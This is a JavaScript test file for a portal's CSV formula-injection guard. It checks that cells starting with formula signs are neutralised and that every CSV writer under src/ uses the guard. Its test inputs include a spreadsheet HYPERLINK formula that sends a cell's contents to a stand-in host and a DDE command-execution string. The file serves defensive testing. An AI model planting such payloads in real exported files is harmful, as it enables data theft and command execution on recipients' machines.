/* Every CSV the portal writes goes through the spreadsheet guard
 * (src/lib/csv-download.ts).
 *
 * A spreadsheet runs a cell that begins with =, +, - or @ as a formula. A
 * formula in a file somebody was sent can read the rest of the sheet or reach
 * out to another machine, and the values in these files are typed by
 * customers, callers and colleagues: a name, a label, a note, a campaign's
 * title. Two exports had the guard; a dozen did not, and two had an older rule
 * that a leading space or a full-width sign walked past.
 *
 * Two halves:
 *   1. the rule itself;
 *   2. a walk over src/ that finds every file that writes CSV and fails if one
 *      does not go through the guard - so the next export cannot be written
 *      without it.
 *
 * Run from the repository root by the core gate, against a fresh bundle.
 */
const fs = require('node:fs');
const path = require('node:path');
const { csvSafeCell, csvGuarded, csvCellText, csvQuoted, csvText, csvValue, csvFileText, CSV_BOM } = require('./csv-download.build.cjs');

let passed = 0;
let failed = 0;
const is = (name, actual, expected) => {
  if (JSON.stringify(actual) === JSON.stringify(expected)) { passed += 1; return; }
  failed += 1;
  console.error(`FAIL ${name}\n  expected ${JSON.stringify(expected)}\n  actual   ${JSON.stringify(actual)}`);
};

/* ---- the rule --------------------------------------------------------------- */
const runs = (cell) => typeof cell === 'string' && /^\s*[=+\-@＝＋－＠]/.test(cell);

for (const formula of ['=1+1', '+12125550100', '-2+3', '@SUM(A1)', '=HYPERLINK("https://evil.invalid/?"&A1,"Open")', '=cmd|\' /C calc\'!A0']) {
  is(`${JSON.stringify(formula)} is written as text`, csvSafeCell(formula), `'${formula}`);
}
/* What the older rule in two exports walked past. */
is('a formula behind a space', csvSafeCell(' =1+1'), "' =1+1");
is('behind several, and a tab', csvSafeCell('  \t=1+1'), "'  \t=1+1");
is('behind a LINE FEED', csvSafeCell('\n=1+1'), "'\n=1+1");
is('behind a carriage return and a line feed', csvSafeCell('\r\n@SUM(A1)'), "'\r\n@SUM(A1)");
is('behind a non-breaking space', csvSafeCell(' =1+1'), "' =1+1");
is('behind a control character', csvSafeCell('\u0001=1+1'), "'\u0001=1+1");
is('the full-width signs', ['＝1+1', '＋1', '－1', '＠SUM(A1)'].map(csvSafeCell), ["'＝1+1", "'＋1", "'－1", "'＠SUM(A1)"]);
is('a cell that begins with a tab, a return or a line feed, whatever follows', ['\tAda', '\rAda', '\nAda'].map(csvSafeCell), ["'\tAda", "'\rAda", "'\nAda"]);
/* What must be left alone. */
is('ordinary text', ['Ada Lovelace', 'a=b', '1+1', 'e-mail', 'x@example.invalid', '', ' leading space', '2026-10-02', '(212) 555-0100'].map(csvSafeCell), ['Ada Lovelace', 'a=b', '1+1', 'e-mail', 'x@example.invalid', '', ' leading space', '2026-10-02', '(212) 555-0100']);
is('a real number stays a number, negative or not', [csvSafeCell(-1.5), csvSafeCell(0), csvSafeCell(42), typeof csvSafeCell(-1.5)], [-1.5, 0, 42, 'number']);
is('a number that arrives as text is text', csvSafeCell('-1.5'), "'-1.5");
is('nothing is nothing', [csvSafeCell(null), csvSafeCell(undefined), csvSafeCell(true)], [null, undefined, true]);
is('guarding twice changes nothing more', csvSafeCell(csvSafeCell('=1+1')), "'=1+1");

is('any value as guarded text', [csvGuarded('=1'), csvGuarded(-2.5), csvGuarded(null), csvGuarded(undefined), csvGuarded(false), csvGuarded('plain'), csvGuarded({ toString: () => '@x' })], ["'=1", '-2.5', '', '', 'false', 'plain', "'@x"]);
is('quoted only where it has to be', [csvCellText('=a,b'), csvCellText('Ada'), csvCellText(-3), csvCellText('say "hi"')], ['"\'=a,b"', 'Ada', '-3', '"say ""hi"""']);
is('always quoted, for the writers that quote every cell', [csvQuoted('+44'), csvQuoted('Ada "the first"'), csvQuoted(7), csvQuoted(null)], ['"\'+44"', '"Ada ""the first"""', '"7"', '""']);

/* The shared writer guards every cell, so everything that uses it is covered. */
{
  const text = csvText(['Name', 'Note', 'Balance'], [['=HYPERLINK("x")', ' @SUM(1)', -12.5], ['Ada, Countess', 'fine', 3]]);
  is('the shared writer guards each cell and leaves a figure a figure', text, 'Name,Note,Balance\n"\'=HYPERLINK(""x"")",\' @SUM(1),-12.5\n"Ada, Countess",fine,3');
  is('no cell it writes is one a spreadsheet would run', text.split('\n').slice(1).flatMap((line) => line.split(',')).filter((cell) => runs(cell.replace(/^"/, ''))).filter((cell) => !/^-?\d/.test(cell)), []);
  is('the file is the same text behind the byte-order mark', csvFileText(['a'], [['=b']]), `${CSV_BOM}a\n'=b`);
  is('quoting itself is unchanged', [csvValue('plain'), csvValue('a,b'), csvValue(0)], ['plain', '"a,b"', '0']);
}

/* ---- the walk --------------------------------------------------------------- */
const root = process.cwd();
const files = [];
const walk = (dir) => {
  for (const entry of fs.readdirSync(dir, { withFileTypes: true })) {
    const full = path.join(dir, entry.name);
    if (entry.isDirectory()) walk(full);
    else if (/\.(ts|tsx)$/.test(entry.name) && !/\.test\.tsx?$/.test(entry.name)) files.push(full);
  }
};
walk(path.join(root, 'src'));

/* A file BUILDS CSV when it joins cells with a comma and says "csv" somewhere;
   it WRITES one when it makes a Blob or a File of type text/csv. */
const builds = (text) => /\.join\(\s*(['"`]),\1\s*\)/.test(text) && /csv/i.test(text);
const writes = (text) => /new (?:Blob|File)\([\s\S]{0,400}?text\/csv/.test(text) || /fileType:\s*['"]text\/csv/.test(text);
/* It is GUARDED when it calls the guard, or builds its text with the shared writer. */
/* (Importing it is not using it: the import lines are not counted.) */
const withoutImports = (text) => text.replace(/^import[\s\S]*?from ['"][^'"]+['"];?$/gm, '');
const guarded = (text) =>
  /\bcsv(?:SafeCell|Guarded|CellText|Quoted)\b/.test(withoutImports(text)) ||
  (/from ['"](?:@\/lib|\.)\/csv-download['"]/.test(text) && /\b(?:csvText|csvFileText|downloadCsv)\(/.test(withoutImports(text)));

/* What is not a file a person opens in a spreadsheet, and why. Each entry must
   still be there and still write CSV, or this list has gone stale. */
const EXEMPT = {
  'src/lib/typed-people.ts': 'the list typed into the contact import, sent to the server as an upload - prefixing a cell would change the name that is saved',
  'src/pages/admin-settings/people/add-users/add-user-info/index.tsx': 'the people-import template: a constant written in the source',
  'src/pages/admin-settings/people/desk-phones/bulk-add.tsx': 'the desk-phone import template: a constant written in the source',
  'src/pages/auto-dialer/dnc/uploadDnc.tsx': 'the do-not-call sample file: a constant written in the source',
  'src/pages/leads/add-group-lead-modal/index.tsx': 'the lead and contact sample files: constants written in the source',
  'src/pages/leads/upload-contacts.tsx/index.tsx': 'the lead and contact sample files: constants written in the source',
  'src/pages/leads/export-contacts.tsx/index.tsx': 'the file is made by the server and saved as it arrives',
};

const sources = files.map((file) => ({ file: path.relative(root, file).split(path.sep).join('/'), text: fs.readFileSync(file, 'utf8') }));
const byFile = new Map(sources.map((source) => [source.file, source]));

/* The modules whose CSV text is guarded where it is built. */
const guardedBuilders = sources.filter((source) => builds(source.text) && guarded(source.text)).map((source) => source.file.replace(/\.tsx?$/, ''));
const importsGuardedBuilder = (source) => {
  const dir = path.posix.dirname(source.file);
  for (const match of source.text.matchAll(/from ['"]([^'"]+)['"]/g)) {
    const spec = match[1];
    const resolved = spec.startsWith('@/') ? `src/${spec.slice(2)}` : spec.startsWith('.') ? path.posix.normalize(path.posix.join(dir, spec)) : '';
    if (resolved && (guardedBuilders.includes(resolved) || guardedBuilders.includes(`${resolved}/index`))) return true;
  }
  return false;
};

const unguarded = [];
for (const source of sources) {
  if (EXEMPT[source.file]) continue;
  if (builds(source.text) && !guarded(source.text)) unguarded.push(`${source.file}: builds CSV rows without the guard`);
  else if (writes(source.text) && !builds(source.text) && !guarded(source.text) && !importsGuardedBuilder(source)) unguarded.push(`${source.file}: writes a CSV file whose text does not come from a guarded writer`);
}
is(`every CSV writer under src/ goes through the guard (${sources.filter((source) => builds(source.text) || writes(source.text)).length} writers found)`, unguarded, []);

const stale = Object.keys(EXEMPT).filter((file) => !byFile.has(file) || !(builds(byFile.get(file).text) || writes(byFile.get(file).text)));
is('every exemption is still a file that writes CSV', stale, []);
is('every exemption says why', Object.values(EXEMPT).every((why) => why.length > 20), true);
is('the walk found the writers it is for', ['src/lib/csv-download', 'src/lib/change-log', 'src/lib/contact-blocking', 'src/lib/destination-rates', 'src/lib/user-roster-export', 'src/lib/fax-ledger'].filter((name) => !guardedBuilders.includes(name)), []);

/* Its control: a writer without the guard is caught, in both shapes. */
{
  const planted = "export const toCsv = (rows) => rows.map((row) => row.map((cell) => `\"${cell}\"`).join(',')).join('\\n'); // csv";
  const blobOnly = "const blob = new Blob([somethingFrom(elsewhere)], { type: 'text/csv;charset=utf-8;' });";
  is('the control: hand-built rows without the guard are found', [builds(planted), guarded(planted)], [true, false]);
  is('the control: a CSV file from an unguarded source is found', [writes(blobOnly), builds(blobOnly), guarded(blobOnly), importsGuardedBuilder({ file: 'src/pages/x.tsx', text: blobOnly })], [true, false, false, false]);
  is('the control: the same rows with the guard pass', guarded(`${planted}\nconst cell = (v) => csvQuoted(v);`), true);
  is('the control: importing the shared file without using its writer is not enough', guarded("import { CSV_BOM } from '@/lib/csv-download';\nconst x = rows.join(',');"), false);
  is('the control: nor is importing the guard without using it', guarded("import { csvQuoted } from '@/lib/csv-download';\nconst x = rows.join(',');"), false);
  is('the control: the guard handed to map() counts as used', guarded("import { csvCellText } from '@/lib/csv-download';\nconst x = rows.map(csvCellText).join(',');"), true);
}

console.log(`csv-guard: ${passed} passed, ${failed} failed`);
if (failed) process.exit(1);
